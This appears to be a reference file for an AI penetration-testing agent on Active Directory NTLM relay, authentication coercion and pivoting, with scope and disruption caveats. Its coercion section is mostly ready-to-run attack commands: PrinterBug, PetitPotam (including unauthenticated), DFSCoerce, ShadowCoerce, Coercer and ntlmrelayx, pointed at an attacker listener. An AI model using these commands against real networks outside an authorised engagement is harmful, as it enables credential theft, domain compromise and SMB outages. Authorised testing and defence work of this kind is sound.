
# AD Relay & Lateral Movement — NTLM Relay, Coercion & Host-to-Host Pivoting

Scope/ROE and severity caveats: see `ad-methodology`. File-specific:
coercion/relay are noisy (multicast poisoning, RPC to named pipes, forced auth
all surface in netflow/EDR). Some primitives disrupt the coerced service —
killing a DHCPv6/DNS-spoof session breaks name resolution; ARP poisoning can
black-hole a subnet; `smbtakeover`/`sc stop` to free port 445 takes SMB offline
until reverted. Flag disruption risk before running.

**Read § Listener Ports before running any capture, relay or file-serving tool below.** It holds
the port-booking rule, the receiver flag sets and what stays the operator's setup. Exec/job
paths for alias-only tools: `references/tooling.md` § Exec-safe tool invocations.

## Scope

- **Coercion** — MS-RPRN/PrinterBug, MS-EFSR/PetitPotam, MS-DFSNM/DFSCoerce, MS-FSRVP/ShadowCoerce, MS-WSP/WSPCoerce, WebClient/WebDAV booster.
- **Name poisoning** — LLMNR/NBT-NS/mDNS (Responder/Inveigh), WPAD spoofing, DHCPv6+mitm6, ADIDNS spoofing.
- **NTLM relay** — session signing/MIC/EPA, ntlmrelayx use-cases (cred dump/SOCKS/account creation/user promotion/RBCD delegation/DCSync), Drop the MIC (CVE-2019-1040), NTLM reflection (CVE-2025-33073), re-authentication past required signing, booked receiver ports and SMB 445 booked by number or through a pivot.
- **Lateral movement** — DCOM (MMC20.Application, ShellWindows/ShellBrowserWindow, Office DCOM, RemotePotato0), SMB share abuse (read enum + write-permission hash farming via SCF/URL/library-ms), PXE boot image attacks (F8/SHIFT+F10 consoles, PowerPXE), PrivExchange-class PushSubscription, PrintNightmare-class driver-install.

## Listener Ports

Core §4 binds every receiver here: only ports the harness allocated — your assignment's port and the
ones `listener_request` returns; never a tool default. A TCP port the protocol fixes (SMB 445, LDAP
389) is booked by its number, `listener_request(port=N)`, where the victim reaches the pod directly;
a refusal says which port the pod must publish (`pod.ports`). Where the victim cannot reach the pod,
a pivot forwards to a booked port as below. Book every other relay/capture receiver, SOCKS port and
SOCKS API port with `listener_request("http")` (there is no relay or SOCKS purpose). Receivers are
long-running: start them with `job_start` (output in `jobs/`), or in a session to interact.

**Where the victim's connection lands.** `$ATTACKER_IP`/`$ATTACKER_HOST`/a listener name in the
commands below is the address the victim dials:
- **HTTP carries its port**: WebDAV paths (`NAME@<HTTP_PORT>/x`, `\\NAME@<HTTP_PORT>\x`), PrivExchange
  (`-ap`), RemotePotato0 (`-t`). Point it at a booked port on the pod — the preferred receiver (needs
  WebClient on the victim and a resolvable name, see `references/relay-poisoning.md` § WebClient / WebDAV coercion booster).
- **SMB never does**: a UNC path and every coercion in SMB mode dial **445/tcp** (Windows Server
  2025-era alternative SMB ports apply only to a mapping you make yourself). Where the victim reaches the pod directly, book 445 with
  `listener_request(port=445)` and let the receiver bind it on the pod. Where it cannot, or another
  row holds 445 (SMB has no other port), receive SMB through a pivot inside the network or wait for
  the port with `waiting_for="port"` (core §7): the pivot binds its 445 and
  forwards it to a booked port where the receiver listens on loopback
  (`skill_ref('internal-methodology', 'pivot-capture-transfer')`, *Inbound Capture Through a
  Pivot*, e.g. `chisel client <POD_IP>:<LISTENER_PORT> 0.0.0.0:445:127.0.0.1:<SMB_PORT>`), and the
  pivot's address is `$ATTACKER_IP`. That bind is a target-side change (`state-change` gate,
  `record_cleanup`); on a Windows pivot 445 belongs to the Server service, and freeing it
  (`smbtakeover`, `sc config LanmanServer start= disabled && sc stop LanmanServer`, PortBender via
  a C2 `rportfwd`) takes that host's SMB offline until reverted — prefer a Linux pivot.
- **Operator setup** — never run from the pod; hand back the operator setup (tool, interface, ports,
  victim segment — UDP, the victim's own segment, or a tool that rewrites the pod's packet filter):
  Responder (poisoners UDP 137/5353/5355, DHCPv6 547, rogue servers on 80/443/445/139/88/389/1433/…
  per `Responder.conf`, also in `-A`/`--analyze`), mitm6 (DNS 53/udp + DHCPv6), krbrelayx (binds
  SMB 445, HTTP 80 and DNS 53 with no port options; its DNS relay goes with mitm6), a WPAD proxy
  (its poisoning leg is the victim's segment; clients fetch `http://wpad/wpad.dat` on 80 and
  ntlmrelayx's served PAC hard-codes `PROXY <host>:80`), ASRepCatcher `relay` (binds 88, flushes
  the pod's iptables).
- **Receivers on a foothold** (Inveigh, Farmer, SharpWebServer, a pivot's forward) are target-side
  listeners: `state-change` gate, `record_cleanup`; taking a port a service on that host uses (the
  Server service's 445 above) is a disruptive change to flag before running.

**ntlmrelayx** starts eight servers unless told otherwise: SMB 445, HTTP 80, WCF 9389, RAW 6666, RPC
135, WinRM 5985 + WinRMS 5986 (no port option: always `--no-winrm-server`), MSSQL 1433, RDP 3389. Every
`ntlmrelayx.py` line in the AD references takes one receiver set (Impacket Exegol fork 0.14.0.dev0):

| Set | Flags |
|---|---|
| `<HTTP_RECEIVER>` | `--http-port <HTTP_PORT> --no-smb-server --no-wcf-server --no-raw-server --no-rpc-server --no-winrm-server --no-mssql-server --no-rdp-server` |
| `<SMB_RECEIVER>` (behind the pivot) | `-ip 127.0.0.1 --smb-port <SMB_PORT> -smb2support --no-http-server --no-wcf-server --no-raw-server --no-rpc-server --no-winrm-server --no-mssql-server --no-rdp-server` |
| `<RECEIVER>` | whichever of the two matches how the victim was coerced: SMB mode (PrinterBug, PetitPotam, DFSCoerce, ShadowCoerce, SMB trap files) → `<SMB_RECEIVER>`; WebDAV/HTTP (`NAME@<HTTP_PORT>`, PushSubscription) → `<HTTP_RECEIVER>` |
| `<SOCKS>` (added to a receiver) | `-socks -socks-port <SOCKS_PORT> -http-api-port <API_PORT>` (defaults 127.0.0.1:1080 and :9090) |

`<SMB_RECEIVER>` behind a pivot binds loopback; where the victim reaches the pod directly, book 445
with `listener_request(port=445)` and use the same flags with `-ip $ATTACKER_IP --smb-port 445`
(bound to the address the victim dials, not every interface). `ntlmrelayx -i` consoles bind
127.0.0.1:11000 upward with no port option: drive the session through `<SOCKS>` instead; hand
back if only a console will do.

Tools through `<SOCKS>`: write `[ProxyList]` / `socks4 127.0.0.1 <SOCKS_PORT>` to a config (e.g.
`/workspace/tmp/relay-socks.conf`) in its own step — a line that writes a file and runs it is refused —
then `proxychains4 -q -f /workspace/tmp/relay-socks.conf <tool>` (the image's `/etc/proxychains.conf`
points at 1080).

**certipy relay** has an SMB receiver only (`-interface`/`-port`, default 0.0.0.0:445): where the
victim reaches the pod directly, book 445 with `listener_request(port=445)` and bind
`-interface $ATTACKER_IP -port 445`; behind the pivot, `-interface 127.0.0.1 -port <SMB_PORT>`.
HTTP-coerced auth goes to ntlmrelayx's `<HTTP_RECEIVER>` instead. **smbserver.py** (payload or
capture share — UNC paths dial 445): direct with `-ip $ATTACKER_IP -port 445` after booking 445,
else `-ip 127.0.0.1 -port <SMB_PORT>` behind the pivot. **coercer** `coerce` binds nothing (SMB
path → 445, i.e. the pivot or the booked 445; HTTP: `--auth-type http --http-port <HTTP_PORT>`);
`scan`/`fuzz` bind their own catcher — SMB on `--smb-port` (default 445, bind-tested even for
HTTP) and HTTP inside `--min-http-port`…`--max-http-port` (default 64000–65000) — so give each a
booked port, or check availability without a listener (`nxc smb … -M coerce_plus`, below).

## Coercion primitives (RPC abuse)

Coercion forces a target (usually a machine account as SYSTEM) to authenticate to an attacker
listener: an authenticated (sometimes unauthenticated) RPC call over a named pipe makes it reach a
UNC path of your choosing, and the machine account authenticates when it does.

| Protocol | Pipe | Vulnerable methods | Requires domain creds | Notes |
|---|---|---|---|---|
| MS-RPRN (PrinterBug) | `\pipe\spoolss` | `RpcRemoteFindFirstPrinterChangeNotificationEx` | Yes | Needs Print Spooler running on target; many DCs now disable it post-PrintNightmare |
| MS-EFSR (PetitPotam) | `\pipe\efsrpc`, `\pipe\lsarpc`, `\pipe\samr`, `\pipe\lsass`, `\pipe\netlogon` | `EfsRpcOpenFileRaw`, `EfsRpcEncryptFileSrv` (partially patched), several others unpatched | Sometimes NULL session works on Server 2016/2019 DCs | Broadest pipe surface |
| MS-DFSNM (DFSCoerce) | `\pipe\netdfs` | `NetrDfsRemoveStdRoot`, `NetrDfsAddStdRoot` | Yes | DC-only target |
| MS-FSRVP (ShadowCoerce) | `\pipe\FssagentRpc` | `IsPathSupported`, `IsPathShadowCopied` | Yes | Needs "File Server VSS Agent Service" enabled; patched by CVE-2022-30154/KB5014692; retry once if it fails first try |
| MS-WSP (WSPCoerce) | Windows Search | n/a | Yes | Workstations only (`wsearch` disabled on servers since 2016); SMB coercion only, target by short hostname not FQDN |

All of them produce an SMB-origin authentication by default, which limits
downstream NTLM relay options (see `references/relay-ntlm.md` § NTLM relay) — pair with **WebClient
abuse** to elicit HTTP instead.

Not RPC, and with no credentials at all: an MDT server whose monitoring service is on (9800/9801) opens a UNC
path of the attacker's choosing as the account that service runs as, the machine account under Local System,
through an unauthenticated XXE (`skill_ref('sccm-methodology', 'mdt')` § Monitoring Service).

**Coercer** (Python) implements every RPC method above in one tool — scan a
target for which methods work, then coerce to a listener:

```bash
# Scan for available coercion methods — scan binds its own catcher: booked ports only (§ Listener Ports)
coercer scan -t $TARGET -u "$USER" -p "$PASSWORD" -d "$DOMAIN" --smb-port <SMB_PORT> \
  --auth-type http --min-http-port <HTTP_PORT> --max-http-port <HTTP_PORT>

# Coerce authentication to your receiver: SMB mode dials 445 ($ATTACKER_IP = the pivot) ...
coercer coerce -t $TARGET -l $ATTACKER_IP -u "$USER" -p "$PASSWORD" -d "$DOMAIN"
# ... HTTP (WebDAV) mode dials the booked port on a resolvable name (see references/relay-poisoning.md § WebClient / WebDAV coercion booster)
coercer coerce -t $TARGET -l "$ATTACKER_NAME" --auth-type http --http-port <HTTP_PORT> -u "$USER" -p "$PASSWORD" -d "$DOMAIN"
```

Individual PoCs (useful when Coercer isn't available or a specific unpatched
method is needed):

```bash
# MS-RPRN / PrinterBug
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/printerbug.py "$DOMAIN/$USER:$PASSWORD@$TARGET" "$ATTACKER_HOST"   # from Linux
SpoolSample.exe "$TARGET_IP" "$ATTACKER_HOST"                           # from a Windows host

# MS-EFSR / PetitPotam (topotam PoC: listener target; the NULL-session variant works on some 2016/2019 DCs)
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d "$DOMAIN" -u "$USER" -p "$PASSWORD" "$ATTACKER_IP" "$TARGET_IP"
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py "$ATTACKER_IP" "$TARGET_IP"     # unauthenticated
# ly4k fork (target path), extra unpatched methods
/opt/tools/PetitPotam_alt/venv/bin/python3 /opt/tools/PetitPotam_alt/petitpotam.py -method AddUsersToFile $TARGET_IP '\\'"$ATTACKER_IP"'\share\foo'

# MS-DFSNM / DFSCoerce
/opt/tools/DFSCoerce/venv/bin/python3 /opt/tools/DFSCoerce/dfscoerce.py -d "$DOMAIN" -u "$USER" -p "$PASSWORD" $ATTACKER_IP $TARGET_IP

# MS-FSRVP / ShadowCoerce
/opt/tools/ShadowCoerce/venv/bin/python3 /opt/tools/ShadowCoerce/shadowcoerce.py -d "$DOMAIN" -u "$USER" -p "$PASSWORD" $ATTACKER_IP $TARGET_IP

# MS-WSP / WSPCoerce (short hostname target, FQDN/NetBIOS listener for Kerberos auth)
WSPCoerce.exe labsw1 172.23.10.109
```

Check reachability/availability before coercing:

```bash
rpcdump.py $TARGET | grep -A 6 "spoolsv"        # Spooler / MS-RPRN
nxc smb <ip> -u 'user' -p 'pass' -M spooler      # Spooler service check
nxc smb <ip> -u 'user' -p 'pass' -M webdav       # WebClient/WebDAV check (see references/relay-poisoning.md § WebClient / WebDAV coercion booster)
nxc smb <ip> -u 'user' -p 'pass' -M coerce_plus   # listener-free: tries each coercion toward 127.0.0.1 (the target itself)
```

SMB-origin coerced auth restricts downstream NTLM relay options — cross-protocol unsigning
(SMB → LDAP) additionally needs CVE-2019-1040/CVE-2019-1166 (`skill_ref('ad-methodology', 'relay-ntlm')`).
WebClient abuse (`skill_ref('ad-methodology', 'relay-poisoning')`) converts an SMB-bound coercion into an
HTTP-bound one, sidestepping signing/MIC entirely. Host-to-host lateral techniques:
`skill_ref('ad-methodology', 'relay-host-to-host')`.
